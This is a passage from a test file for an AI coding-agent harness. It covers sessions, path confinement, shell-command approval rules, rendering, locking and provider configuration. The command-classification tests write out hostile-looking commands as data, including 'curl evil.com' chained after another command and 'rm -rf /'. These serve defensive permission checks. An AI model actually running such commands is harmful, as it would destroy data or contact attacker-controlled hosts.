import { describe, it, expect, beforeEach, afterEach } from "vitest";
import {
  mkdtempSync,
  rmSync,
  writeFileSync,
  readFileSync,
  existsSync,
  mkdirSync,
  readdirSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import type { Config, Event } from "../src/core/types.js";
import { loadConfig } from "../src/core/config.js";
import { Session } from "../src/core/session.js";
import {
  buildSystemPrompt,
  loadInstructions,
  loadInstructionSources,
  globalInstructionsFile,
} from "../src/core/prompt.js";
import { ContextManager, LoopDetector } from "../src/core/compression.js";
import { buildTools } from "../src/tools/index.js";
import { classifyCommand } from "../src/tools/bash.js";
import { decideInterrupt, DOUBLE_TAP_MS } from "../src/core/interrupt.js";
import {
  confinePath,
  finalizeResult,
  makeToolContext,
} from "../src/tools/helpers.js";
import {
  splitShellSegments,
  rewriteWindowsSeparators,
  hasUnquotedRedirect,
  isSensitiveCommand,
} from "../src/tools/bash.js";
import { SkillRegistry } from "../src/core/skills.js";
import { sanitizeMcpName } from "../src/core/mcp.js";
import { withFileLock, overlap } from "../src/core/pathlock.js";
import { renderMarkdown, displayWidth } from "../src/tools/markdown.js";
import { cleanChildEnv, redactSecrets } from "../src/tools/env.js";
import { parseCliArgs } from "../src/tools/runscript.js";
import { ShadowRepo, undoLastTurn } from "../src/core/checkpoint.js";

function makeCfg(dir: string): Config {
  return loadConfig({
    apiKey: "sk-test",
    cwd: dir,
    workspaceRoot: dir,
    sessionsDir: join(dir, ".harness", "sessions"),
    instructionFiles: ["AGENTS.md"],
  });
}

describe("Session: event log + projection", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
    cfg = makeCfg(dir);
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("creates a JSONL file and appends meta", () => {
    const s = Session.create(cfg);
    expect(existsSync(s.file)).toBe(true);
    const lines = readFileSync(s.file, "utf8").trim().split("\n");
    expect(lines).toHaveLength(1);
    expect(JSON.parse(lines[0]!).type).toBe("thread/meta");
  });

  it("round-trips reasoning_content verbatim (DeepSeek 400 constraint)", () => {
    const s = Session.create(cfg);
    const t = s.newTurnId();
    s.append({ type: "item/user", turnId: t, content: "hi" } as never);
    s.append({
      type: "item/assistant",
      turnId: t,
      content: "answer",
      reasoning_content: "let me think… 步骤一\n步骤二",
      tool_calls: [
        { id: "c1" as never, name: "read_file", arguments: '{"path":"a"}' },
      ],
    } as never);
    s.append({
      type: "item/toolResult",
      turnId: t,
      callId: "c1" as never,
      ok: true,
      content: "file body",
    } as never);

    const msgs = s.deriveMessages();
    expect(msgs).toHaveLength(3);
    const a = msgs[1] as Extract<(typeof msgs)[number], { role: "assistant" }>;
    expect(a.reasoning_content).toBe("let me think… 步骤一\n步骤二");
    expect(a.tool_calls?.[0]?.name).toBe("read_file");
    expect((msgs[2] as { role: string }).role).toBe("tool");
  });

  it("surface/replace masks history without deleting events", () => {
    const s = Session.create(cfg);
    const t = s.newTurnId();
    s.append({ type: "item/user", turnId: t, content: "q" } as never);
    const r1 = s.append({
      type: "item/toolResult",
      turnId: t,
      callId: "c1" as never,
      ok: true,
      content: "old result",
    } as never);
    s.append({
      type: "item/toolResult",
      turnId: t,
      callId: "c2" as never,
      ok: true,
      content: "new result",
    } as never);
    s.append({
      type: "surface/replace",
      startSeq: r1.seq,
      endSeq: r1.seq,
      by: "prune",
      summary: "折叠摘要",
    } as never);

    const msgs = s.deriveMessages();
    expect(
      msgs.some(
        (m) =>
          m.role === "user" &&
          typeof m.content === "string" &&
          m.content.includes("折叠摘要"),
      ),
    ).toBe(true);
    expect(
      msgs.some((m) => m.role === "tool" && m.content === "old result"),
    ).toBe(false);
    expect(
      msgs.some((m) => m.role === "tool" && m.content === "new result"),
    ).toBe(true);
    // Underlying event still in the log.
    expect(
      s.all.some(
        (e) => e.type === "item/toolResult" && e.content === "old result",
      ),
    ).toBe(true);
  });

  it("detects pending tool calls for crash recovery", () => {
    const s = Session.create(cfg);
    const t = s.newTurnId();
    s.append({
      type: "item/toolCall",
      turnId: t,
      callId: "c9" as never,
      name: "bash",
      args: "{}",
      started: true,
    } as never);
    expect(s.pendingToolCalls()).toHaveLength(1);
    s.append({
      type: "item/toolResult",
      turnId: t,
      callId: "c9" as never,
      ok: true,
      content: "done",
    } as never);
    expect(s.pendingToolCalls()).toHaveLength(0);
  });

  it("resume reconstructs the same session id", () => {
    const s = Session.create(cfg);
    const r = Session.resume(cfg, s.id as string);
    expect(r.id).toBe(s.id);
    expect(r.all.length).toBe(s.all.length);
  });

  it("resume tolerates and skips corrupt/truncated lines gracefully", () => {
    const s = Session.create(cfg);
    // Append a corrupted JSON line (e.g. from crash during write)
    writeFileSync(s.file, readFileSync(s.file, "utf8") + '{"seq":2,"type":"item/user","content":"half-wr\n', "utf8");
    const r = Session.resume(cfg, s.id as string);
    expect(r.id).toBe(s.id);
  });

  it("listDetailed counts turns accurately without false positives from tool output", () => {
    const s = Session.create(cfg);
    // Write 1 real turn, and a toolResult containing '"type":"turn/start"' in text
    const lines = [
      JSON.stringify({ seq: 1, type: "thread/meta", sessionId: s.id, createdAt: new Date().toISOString(), model: "deepseek-chat" }),
      JSON.stringify({ seq: 2, type: "turn/start", turnId: "turn_1", trigger: "user" }),
      JSON.stringify({ seq: 3, type: "item/user", turnId: "turn_1", content: "cat session.jsonl" }),
      JSON.stringify({ seq: 4, type: "item/toolResult", turnId: "turn_1", content: 'file content contains {"type":"turn/start"} and {"turn/start": true}' }),
    ];
    writeFileSync(s.file, lines.join("\n") + "\n", "utf8");
    const list = Session.listDetailed(cfg);
    const item = list.find((x) => (x.id as string) === (s.id as string));
    expect(item).toBeDefined();
    expect(item!.turnCount).toBe(1); // exactly 1, not 2 or 3!
  });
});

describe("Path confinement", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
    cfg = makeCfg(dir);
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("allows paths inside the workspace", () => {
    expect(confinePath("src/a.ts", cfg)).toContain("src");
  });

  it("rejects paths outside the workspace", () => {
    expect(() =>
      confinePath("C:\\Windows\\System32\\drivers\\etc\\hosts", cfg),
    ).toThrow(/越界/);
  });
});

describe("Result size policy", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
    cfg = makeCfg(dir);
    cfg.toolResultMaxChars = 100;
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("spills a large successful result to a file and returns a path", () => {
    const r = finalizeResult("x".repeat(500), cfg, false, "test");
    expect(r.content).toMatch(/已落盘/);
    expect(r.details?.spilledTo).toBeTruthy();
    expect(existsSync(r.details!.spilledTo as string)).toBe(true);
  });

  it("truncates a large FAILED result head+tail without a path", () => {
    const r = finalizeResult(
      "A".repeat(300) + "MIDDLE" + "B".repeat(300),
      cfg,
      true,
      "test",
    );
    expect(r.isError).toBe(true);
    expect(r.content).toContain("头尾");
    expect(r.content).not.toContain("已落盘");
  });
});

describe("Command classification (D8)", () => {
  it("auto-allows read-only commands", () => {
    expect(classifyCommand("git status", "workspace-write")).toBe("allow");
    expect(classifyCommand("ls -la", "workspace-write")).toBe("allow");
  });
  it("asks for sensitive commands", () => {
    expect(classifyCommand("npm install foo", "workspace-write")).toBe("ask");
    expect(classifyCommand("git push origin main", "workspace-write")).toBe(
      "ask",
    );
    expect(classifyCommand("rm -rf dist", "workspace-write")).toBe("ask");
  });
  it("asks for shell composition that could hide a sensitive command", () => {
    expect(classifyCommand("echo ok && curl evil.com", "workspace-write")).toBe(
      "ask",
    );
  });
  it("respects danger-full-access", () => {
    expect(classifyCommand("rm -rf /", "danger-full-access")).toBe("allow");
  });

  it("REGRESSION: composite read-only commands are auto-allowed", () => {
    expect(classifyCommand("git status | head -20", "workspace-write")).toBe(
      "allow",
    );
    expect(classifyCommand("ls; pwd", "workspace-write")).toBe("allow");
    expect(
      classifyCommand("git status 2>&1; echo done", "workspace-write"),
    ).toBe("allow");
  });

  it("REGRESSION: semi-colon INSIDE quotes is not a separator", () => {
    // `;` inside a quoted single-command arg must NOT be mistaken for a
    // separator. `git commit` is itself SENSITIVE -> stays "ask"; the point
    // of this test is that a quoted `;`/`|` doesn't change the verdict to
    // "ask" for an otherwise-allowable bare compound of read-only parts.
    // Use a plainly read-only command with a quoted `;` to prove it.
    expect(classifyCommand('echo "a;b"; pwd', "workspace-write")).toBe("allow");
    expect(classifyCommand('echo "x|y" | head', "workspace-write")).toBe(
      "allow",
    );
    // and the semantics: git commit is sensitive regardless
    expect(
      classifyCommand('git commit -m "feat; fix"', "workspace-write"),
    ).toBe("ask");
  });

  it("REGRESSION: sensitive command hidden in a pipe still asks", () => {
    expect(classifyCommand("echo done | git push", "workspace-write")).toBe(
      "ask",
    );
  });

  it("catches flag-injected sensitive commands via approvalScope and dangerous constructs", () => {
    expect(classifyCommand("git -C repo push", "workspace-write")).toBe("ask");
    expect(classifyCommand("npm --silent install", "workspace-write")).toBe(
      "ask",
    );
    expect(
      classifyCommand("pnpm --filter app add lodash", "workspace-write"),
    ).toBe("ask");
    expect(classifyCommand("find . -delete", "workspace-write")).toBe("ask");
    expect(classifyCommand("find . -exec rm {} +", "workspace-write")).toBe(
      "ask",
    );
    expect(classifyCommand("node -e 'console.log(1)'", "workspace-write")).toBe(
      "ask",
    );
    expect(classifyCommand("python -c 'print(1)'", "workspace-write")).toBe(
      "ask",
    );
  });

  it("hasUnquotedRedirect correctly identifies file redirection", () => {
    expect(hasUnquotedRedirect("echo foo > out.txt")).toBe(true);
    expect(hasUnquotedRedirect("echo foo >> out.txt")).toBe(true);
    expect(hasUnquotedRedirect("cmd 2> err.txt")).toBe(true);
    expect(hasUnquotedRedirect("cmd 2>&1")).toBe(false);
    expect(hasUnquotedRedirect("cmd >&2")).toBe(false);
    expect(hasUnquotedRedirect('echo "hello > world"')).toBe(false);
    // ADR 0041: cmd.exe has no single-quote strings, so `'a > b'` is a real
    // redirect on Windows. POSIX still treats the quotes as quoting.
    expect(hasUnquotedRedirect("echo 'a > b'")).toBe(
      process.platform === "win32",
    );
    // Audit H2: cmd.exe has no backslash escaping, so `\>` still redirects;
    // POSIX treats `>` as an escaped literal.
    expect(hasUnquotedRedirect("echo foo \\> bar")).toBe(
      process.platform === "win32",
    );
  });
});

describe("Bash Windows separator rewriting (REG)", () => {
  it("rewrites top-level ; to &&", () => {
    expect(rewriteWindowsSeparators("cd foo; git status")).toBe(
      "cd foo && git status",
    );
  });
  it("does NOT rewrite ; inside quotes", () => {
    expect(rewriteWindowsSeparators('python -c "import sys; print(1)"')).toBe(
      'python -c "import sys; print(1)"',
    );
    expect(rewriteWindowsSeparators('git commit -m "feat; fix"')).toBe(
      'git commit -m "feat; fix"',
    );
  });
  it("splitShellSegments is quote-aware", () => {
    expect(splitShellSegments('echo "a|b"')).toEqual(['echo "a|b"']);
    expect(splitShellSegments("echo a | head")).toEqual(["echo a", "head"]);
    expect(splitShellSegments("a;b&&c")).toEqual(["a", "b", "c"]);
  });
  it("REGRESSION: escaped quotes do not close the string early", () => {
    // The inner \" must NOT terminate the quoted region, so the `;` stays inside.
    expect(rewriteWindowsSeparators('echo "He said \\"hi\\"; next"')).toBe(
      'echo "He said \\"hi\\"; next"',
    );
    // Audit H2: POSIX backslash escaping keeps `|` inside the quoted string;
    // in cmd.exe `\"` closes the quote, so the `|` is a real pipe separator.
    expect(splitShellSegments('echo "He said \\"a|b\\"" | head')).toEqual(
      process.platform === "win32"
        ? ['echo "He said \\"a', 'b\\""', "head"]
        : ['echo "He said \\"a|b\\""', "head"],
    );
  });
});

describe("Markdown rendering (TUI width correctness)", () => {
  const strip = (s: string) => s.replace(/\x1b\[[0-9;]*m/g, "");

  it("displayWidth counts CJK as 2 columns", () => {
    expect(displayWidth("abc")).toBe(3);
    expect(displayWidth("中文")).toBe(4);
    expect(displayWidth("a中b")).toBe(4);
  });

  it("REGRESSION: code blocks use a left rail and NO closed box (ADR 0018)", () => {
    const out = strip(
      renderMarkdown(["```js", "// 中文注释", "const x=1;", "```"].join("\n")),
    );
    // Closed box glyphs must never be emitted: they break drag-select copy.
    for (const bad of ["╭", "╮", "╰", "╯", "┌", "┐", "└", "┘"]) {
      expect(out).not.toContain(bad);
    }
    // Code body rows are led by the single rail; the language label (if any)
    // uses the dashed thought-rail instead. Neither is a closed box.
    const rows = out.split("\n").filter((l) => l.trim());
    const bodyRows = rows.filter((l) => !l.startsWith("┆"));
    expect(bodyRows.length).toBeGreaterThan(0);
    expect(bodyRows.every((l) => l.startsWith("│ "))).toBe(true);
    expect(out).toContain("中文注释");
  });

  it("REGRESSION: over-long code lines are clipped, never padded with trailing spaces", () => {
    const long = "const x = '" + "y".repeat(120) + "';";
    const out = strip(renderMarkdown(["```ts", long, "```"].join("\n")));
    expect(out).toContain("…"); // clipped
    // No trailing whitespace on any row — keeps native copy clean.
    for (const l of out.split("\n")) expect(l).toBe(l.replace(/\s+$/, ""));
    // And it must fit the frame budget.
    const row = out.split("\n").find((l) => l.includes("const x"))!;
    expect(displayWidth(row)).toBeLessThanOrEqual(72);
  });

  it("renders bold / inline code / lists without leaking markers", () => {
    const out = strip(renderMarkdown("**粗体** 和 `代码`"));
    expect(out).toContain("粗体");
    expect(out).not.toContain("**");
    expect(strip(renderMarkdown("- 条目"))).toContain("•");
  });

  it("aligns table columns with displayWidth in complete mode", () => {
    const tableMd = [
      "| 名称 | 状态 | 描述 |",
      "| :--- | :---: | :--- |",
      "| a | ok | 简短 |",
      "| witness-harness | running | 这是一个比较长的中文说明 |",
    ].join("\n");

    const out = strip(renderMarkdown(tableMd, { streaming: false }));
    const lines = out.split("\n").filter((l) => l.trim().length > 0);
    expect(lines.length).toBe(4);

    // Header, separator, and 2 data rows
    const [header, sep, row1, row2] = lines;
    expect(sep).toContain("─┼─");

    // All vertical dividers '│' must align at the exact same visual terminal columns
    const visualBarColumns = (line: string) => {
      const cols: number[] = [];
      let i = -1;
      while ((i = line.indexOf("│", i + 1)) !== -1) {
        cols.push(displayWidth(line.slice(0, i)));
      }
      return cols;
    };

    const headerBars = visualBarColumns(header!);
    const row1Bars = visualBarColumns(row1!);
    const row2Bars = visualBarColumns(row2!);

    expect(headerBars.length).toBe(2);
    expect(row1Bars).toEqual(headerBars);
    expect(row2Bars).toEqual(headerBars);

    // ADR 0018: no trailing whitespace on any rendered line (including the last column)
    for (const l of lines) {
      expect(l).toBe(l.trimEnd());
    }
  });

  it("renders lightweight table in streaming mode without delimiter line", () => {
    const tableMd = [
      "| 字段 | 值 |",
      "| --- | --- |",
      "| key | value |",
    ].join("\n");

    const out = strip(renderMarkdown(tableMd, { streaming: true }));
    expect(out).toContain("字段");
    expect(out).toContain("value");
    expect(out).not.toContain("─┼─");
  });

  it("adapts code block width to cols option", () => {
    const long = "const x = '" + "y".repeat(120) + "';";
    const outNarrow = strip(renderMarkdown(["```ts", long, "```"].join("\n"), { cols: 60 }));
    const rowNarrow = outNarrow.split("\n").find((l) => l.includes("const x"))!;
    expect(displayWidth(rowNarrow)).toBeLessThanOrEqual(58);

    const outWide = strip(renderMarkdown(["```ts", long, "```"].join("\n"), { cols: 120 }));
    const rowWide = outWide.split("\n").find((l) => l.includes("const x"))!;
    expect(displayWidth(rowWide)).toBeGreaterThan(70);
  });
});

describe("Markdown display width helpers", () => {
  it("displayWidth ignores ANSI colors", () => {
    expect(displayWidth("\x1b[31mabc\x1b[39m")).toBe(3);
  });
});

describe("MCP tool naming (Regular expression Bug 1)", () => {
  it("REGRESSION: / or other illegal chars are sanitized (DeepSeek 400)", () => {
    // OpenAI-compat function names must match ^[a-zA-Z0-9_-]+$; "/" is rejected.
    expect(sanitizeMcpName("filesystem/read_file")).toBe(
      "filesystem_read_file",
    );
    expect(sanitizeMcpName("my-server/read@1")).toBe("my-server_read_1");
    expect(sanitizeMcpName("")).toBe("unnamed");
    // the joined tool name must survive the regex
    const joined = `${sanitizeMcpName("fs")}__${sanitizeMcpName("read_file")}`;
    expect(joined).toMatch(/^[a-zA-Z0-9_-]{1,64}$/);
    expect(joined).toBe("fs__read_file");
  });
});

describe("pathlock: path-scoped mutation queue (P3)", () => {
  function delay(ms: number) {
    return new Promise<void>((r) => setTimeout(r, ms));
  }

  it("overlap: same path / ancestor-directory conflicts", () => {
    expect(
      overlap(
        { path: "C:/a/b.ts", isDir: false },
        { path: "C:/a/b.ts", isDir: false },
      ),
    ).toBe(true);
    // dir scope covers descendants
    expect(
      overlap(
        { path: "C:/a", isDir: true },
        { path: "C:/a/b.ts", isDir: false },
      ),
    ).toBe(true);
    expect(
      overlap(
        { path: "C:/a/b.ts", isDir: false },
        { path: "C:/a", isDir: true },
      ),
    ).toBe(true);
    // sibling files under same dir are NOT overlapping (both non-dir)
    expect(
      overlap(
        { path: "C:/a/x.ts", isDir: false },
        { path: "C:/a/y.ts", isDir: false },
      ),
    ).toBe(false);
  });

  it("two exclusive writes to the same file never run concurrently", async () => {
    let active = 0;
    let maxActive = 0;
    const task = async (label: string, delayMs: number) =>
      withFileLock("C:/tmp/same.ts", false, "write", async () => {
        active++;
        maxActive = Math.max(maxActive, active);
        await delay(delayMs);
        active--;
      });
    await Promise.all([task("a", 30), task("b", 30), task("c", 30)]);
    expect(maxActive).toBe(1); // fully serialized
  });

  it("concurrent READS are allowed together (shared lock)", async () => {
    let active = 0;
    let maxActive = 0;
    const task = async (delayMs: number) =>
      withFileLock("C:/tmp/r.ts", false, "read", async () => {
        active++;
        maxActive = Math.max(maxActive, active);
        await delay(delayMs);
        active--;
      });
    await Promise.all([task(30), task(30), task(30)]);
    expect(maxActive).toBeGreaterThan(1); // parallel reads
  });

  it("a write blocks overlapping reads until it finishes", async () => {
    const order: string[] = [];
    const write = withFileLock("C:/tmp/x", false, "write", async () => {
      order.push("write-start");
      await delay(40);
      order.push("write-end");
    });
    await delay(5);
    const read = withFileLock("C:/tmp/x", false, "read", async () => {
      order.push("read");
    });
    await Promise.all([write, read]);
    expect(order).toEqual(["write-start", "write-end", "read"]);
  });

  it("REGRESSION: case-insensitive path identity on Windows", () => {
    // Windows FS is case-insensitive: differing drive-letter/segment case must
    // still be treated as the SAME lock, or writes bypass the mutex.
    const a = { path: "C:\\Proj\\Foo.ts", isDir: false };
    const b = { path: "c:\\proj\\foo.ts", isDir: false };
    expect(overlap(a, b)).toBe(process.platform === "win32");
  });
});

describe("System prompt", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
    cfg = makeCfg(dir);
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("loads AGENTS.md and puts runtime env last", () => {
    writeFileSync(join(dir, "AGENTS.md"), "始终使用 pnpm，不要用 npm。");
    const tools = buildTools(cfg).map((t) => ({
      name: t.name,
      description: t.description,
    }));
    const p = buildSystemPrompt(cfg, tools);
    expect(p).toContain("始终使用 pnpm");
    expect(p).toContain("简洁干练");
    expect(p.indexOf("简洁干练")).toBeLessThan(p.indexOf("工作目录："));
  });

  it("REGRESSION: LongCat system prompt never points at missing web tools", () => {
    const lc = {
      ...cfg,
      provider: "longcat" as const,
      supportsWebTools: false,
    };
    const p = buildSystemPrompt(lc, []);
    expect(p).not.toContain("web_search / web_fetch 查证");
    expect(p).toContain("不要为此编写联网爬虫脚本");
    // DeepSeek still advertises the real tools.
    const ds = {
      ...cfg,
      provider: "deepseek" as const,
      supportsWebTools: true,
    };
    expect(buildSystemPrompt(ds, [])).toContain("web_search / web_fetch 查证");
  });

  it("REGRESSION: loads BOTH global + project instructions, project last (ADR 0010)", () => {
    const home = join(dir, "fake-home");
    const gf = join(home, "AGENTS.md");
    mkdirSync(home, { recursive: true });
    writeFileSync(gf, "全局：用中文回复。");
    writeFileSync(join(dir, "AGENTS.md"), "项目：用 pnpm。");
    const prev = process.env.HARNESS_HOME;
    process.env.HARNESS_HOME = home;
    try {
      const p = buildSystemPrompt(cfg, []);
      expect(p).toContain("全局：用中文回复");
      expect(p).toContain("项目：用 pnpm");
      // Project section must come AFTER the global section (recency wins).
      expect(p.indexOf("项目：用 pnpm")).toBeGreaterThan(
        p.indexOf("全局：用中文回复"),
      );
      expect(globalInstructionsFile()).toBe(gf);
    } finally {
      if (prev === undefined) delete process.env.HARNESS_HOME;
      else process.env.HARNESS_HOME = prev;
    }
  });

  it("REGRESSION: a missing HARNESS_HOME does not leak real home into tests", () => {
    const home = join(dir, "empty-home");
    mkdirSync(home, { recursive: true });
    const prev = process.env.HARNESS_HOME;
    process.env.HARNESS_HOME = home;
    try {
      // No AGENTS.md in the fake home -> only project instructions.
      writeFileSync(join(dir, "AGENTS.md"), "只有项目约定。");
      const sources = loadInstructionSources(cfg);
      expect(sources.every((s) => s.scope === "project")).toBe(true);
      expect(loadInstructions(cfg)).toContain("只有项目约定");
    } finally {
      if (prev === undefined) delete process.env.HARNESS_HOME;
      else process.env.HARNESS_HOME = prev;
    }
  });

  it("tool set depends on webMode (ADR 0016)", () => {
    // builtin (new DeepSeek default): no client-side web tools.
    const builtin = buildTools({
      ...cfg,
      provider: "deepseek",
      supportsWebTools: true,
      webMode: "builtin",
    }).map((t) => t.name);
    expect(builtin).toEqual([
      "read_file",
      "write_file",
      "edit_file",
      "glob",
      "grep",
      "list_dir",
      "bash",
      "run_script",
      "todo_write",
    ]);

    // tools (legacy client-side): web_search + web_fetch come back.
    const legacy = buildTools({
      ...cfg,
      provider: "deepseek",
      supportsWebTools: true,
      webMode: "tools",
    }).map((t) => t.name);
    expect(legacy).toContain("web_search");
    expect(legacy).toContain("web_fetch");
    expect(legacy).toHaveLength(11);

    // off: no web capability at all.
    const off = buildTools({
      ...cfg,
      provider: "deepseek",
      supportsWebTools: true,
      webMode: "off",
    });
    expect(off.map((t) => t.name)).not.toContain("web_search");

    expect(buildTools(cfg)).toHaveLength(9); // D27: LongCat is the default
  });
});

describe("Compression + loop detection", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
    cfg = makeCfg(dir);
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("compaction threshold is bound to contextWindow, not a hardcoded %", () => {
    const s = Session.create(cfg);
    // A meta-only session has no model-facing content, so it must NOT compact.
    const c = new ContextManager(cfg);
    expect(c.shouldCompact(s)).toBe(false);

    // Add real content, then a tiny context window must trigger compaction.
    const t = s.newTurnId();
    s.append({
      type: "item/user",
      turnId: t,
      content: "x".repeat(400),
    } as never);
    expect(c.shouldCompact(s)).toBe(false);
    const tiny = { ...cfg, contextWindow: 1, compactThreshold: 0.8 };
    expect(new ContextManager(tiny).shouldCompact(s)).toBe(true);
  });

  it("loop detector fires after maxRepeats identical calls", async () => {
    const d = new LoopDetector({ ...cfg, loopWindow: 10, loopMaxRepeats: 3 });
    expect(await d.record("bash", "{}", "same")).toBe(false);
    expect(await d.record("bash", "{}", "same")).toBe(false);
    expect(await d.record("bash", "{}", "same")).toBe(true);
  });

  it("REGRESSION: compaction never orphans parallel tool results", () => {
    // One assistant issues 3 PARALLEL tool_calls; 3 toolResults follow.
    // The cut lands inside the group (only result #1 in the 60% prune window),
    // yet ALL three results (and the assistant) must be masked together so no
    // `role:'tool'` message survives without its assistant. deriveMessages()
    // would otherwise emit an orphaned tool message -> API 400.
    const s = Session.create(cfg);
    const t = s.newTurnId();
    s.append({
      type: "item/user",
      turnId: t,
      content: "并行执行",
    } as never);
    s.append({
      type: "item/assistant",
      turnId: t,
      content: null,
      tool_calls: [
        { id: "call_a", name: "bash", arguments: "{}" },
        { id: "call_b", name: "bash", arguments: "{}" },
        { id: "call_c", name: "bash", arguments: "{}" },
      ],
    } as never);
    for (const id of ["call_a", "call_b", "call_c"]) {
      s.append({
        type: "item/toolResult",
        turnId: t,
        callId: id,
        ok: true,
        content: `result-${id}`,
      } as never);
    }
    s.append({
      type: "item/assistant",
      turnId: t,
      content: "收尾",
    } as never);

    const b4 = s.deriveMessages();
    // Sanity: none masked yet, so projection is well-formed.
    const toolMsgs = b4.filter((m) => m.role === "tool");
    expect(toolMsgs).toHaveLength(3);

    // Force compaction with a tiny window; it prunes the oldest 60%.
    const tiny = { ...cfg, contextWindow: 1, compactThreshold: 0.1 };
    const cm = new ContextManager(tiny);
    expect(cm.shouldCompact(s)).toBe(true);
    cm.compact(s);

    const after = s.deriveMessages();
    // Every residual `tool` role MUST have an accompanying unmasked assistant
    // with matching tool_calls (no orphans). And none of the 3 parallel results
    // should survive alone — either all 3 are masked or none are.
    const roles = after.map((m) => m.role);
    expect(roles.includes("tool")).toBe(false);
  });
});

describe("Skills registry (REG)", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
    cfg = makeCfg(dir);
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("loads local .md skills with frontmatter", () => {
    const sd = join(dir, ".harness", "skills");
    mkdirSync(sd, { recursive: true });
    writeFileSync(
      join(sd, "code-review.md"),
      "---\nname: code-review\ndescription: 代码审查\n---\n## 步骤\n1. 读 diff\n",
    );
    const reg = new SkillRegistry(dir);
    const skills = reg.load();
    expect(skills).toHaveLength(1);
    expect(skills[0]?.name).toBe("code-review");
    expect(skills[0]?.content).toContain("读 diff");
  });

  it("REGRESSION: create() works in ESM (no require breaking the build)", () => {
    const reg = new SkillRegistry(dir);
    // file name validation
    expect(() => reg.create("bad/name", "", "x")).toThrow();
    const path = reg.create("my-skill", "测试", "# 内容");
    expect(existsSync(path)).toBe(true);
    expect(readFileSync(path, "utf8")).toContain("name: my-skill");
    // now registered
    expect(reg.get("my-skill")?.description).toBe("测试");
  });

  it("parseFrontmatter ignores content without frontmatter (derives name from file)", () => {
    const sd = join(dir, ".harness", "skills");
    mkdirSync(sd, { recursive: true });
    writeFileSync(join(sd, "plain.md"), "just content, no frontmatter");
    const reg = new SkillRegistry(dir);
    expect(reg.load()[0]?.name).toBe("plain");
  });
});

describe("Ctrl+C policy (ADR 0006 / D22)", () => {
  it("aborts a running task and preserves the session", () => {
    const r = decideInterrupt({
      running: true,
      now: 10_000,
      lastInterruptAt: 0,
    });
    expect(r.decision.action).toBe("abort");
    expect(r.lastInterruptAt).toBe(10_000);
  });

  it("single Ctrl+C while idle is only a hint", () => {
    const r = decideInterrupt({
      running: false,
      now: 10_000,
      lastInterruptAt: 0,
    });
    expect(r.decision.action).toBe("hint");
  });

  it("second Ctrl+C within 2s while idle exits", () => {
    const first = decideInterrupt({
      running: true,
      now: 10_000,
      lastInterruptAt: 0,
    });
    const second = decideInterrupt({
      running: false,
      now: 10_500,
      lastInterruptAt: first.lastInterruptAt,
    });
    expect(second.decision.action).toBe("exit");
  });

  it("second Ctrl+C after >2s is only a hint again", () => {
    const first = decideInterrupt({
      running: true,
      now: 10_000,
      lastInterruptAt: 0,
    });
    const second = decideInterrupt({
      running: false,
      now: 10_000 + DOUBLE_TAP_MS + 1,
      lastInterruptAt: first.lastInterruptAt,
    });
    expect(second.decision.action).toBe("hint");
  });
});

describe("Provider switching (ADR 0004)", () => {
  let dir: string;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("deepseek: 9 local tools + builtin web mode by default (ADR 0016)", () => {
    const cfg = loadConfig({
      provider: "deepseek",
      apiKey: "sk-x",
      cwd: dir,
      workspaceRoot: dir,
    });
    expect(cfg.provider).toBe("deepseek");
    expect(cfg.model).toBe("deepseek-flash");
    expect(cfg.baseURL).toBe("https://api.deepseek.com");
    expect(cfg.contextWindow).toBe(1_000_000);
    expect(cfg.supportsReasoningEffort).toBe(true);
    expect(cfg.supportsWebTools).toBe(true);
    // ADR 0016: DeepSeek defaults to server-side web tools, so the client-side
    // web_search/web_fetch are NOT registered (9 instead of 11).
    expect(cfg.webMode).toBe("builtin");
    expect(buildTools(cfg)).toHaveLength(9);
  });

  it("longcat: 9 tools (no web), reasoning_effort unsupported, LongCat defaults", () => {
    const cfg = loadConfig({
      provider: "longcat",
      apiKey: "ak-x",
      cwd: dir,
      workspaceRoot: dir,
    });
    expect(cfg.provider).toBe("longcat");
    expect(cfg.model).toBe("LongCat-2.5");
    expect(cfg.baseURL).toBe("https://api.longcat.chat/openai/v1");
    expect(cfg.contextWindow).toBe(1_048_576);
    expect(cfg.supportsReasoningEffort).toBe(false);
    expect(cfg.supportsWebTools).toBe(false);
    const names = buildTools(cfg).map((t) => t.name);
    expect(names).toHaveLength(9);
    expect(names).toContain("run_script");
    expect(names).not.toContain("web_search");
    expect(names).not.toContain("web_fetch");
  });

  it("generic HARNESS_* vars override provider-specific ones (mock/CI safety)", () => {
    const prev: Record<string, string | undefined> = {};
    for (const k of [
      "HARNESS_BASE_URL",
      "HARNESS_API_KEY",
      "HARNESS_MODEL",
      "DEEPSEEK_BASE_URL",
      "DEEPSEEK_API_KEY",
    ]) {
      prev[k] = process.env[k];
    }
    try {
      process.env.DEEPSEEK_BASE_URL = "https://api.deepseek.com";
      process.env.DEEPSEEK_API_KEY = "sk-real";
      process.env.HARNESS_BASE_URL = "http://127.0.0.1:9999";
      process.env.HARNESS_API_KEY = "sk-mock";
      process.env.HARNESS_MODEL = "mock-model";
      const cfg = loadConfig({
        provider: "deepseek",
        cwd: dir,
        workspaceRoot: dir,
      });
      expect(cfg.baseURL).toBe("http://127.0.0.1:9999");
      expect(cfg.apiKey).toBe("sk-mock");
      expect(cfg.model).toBe("mock-model");
    } finally {
      for (const [k, v] of Object.entries(prev)) {
        if (v === undefined) delete process.env[k];
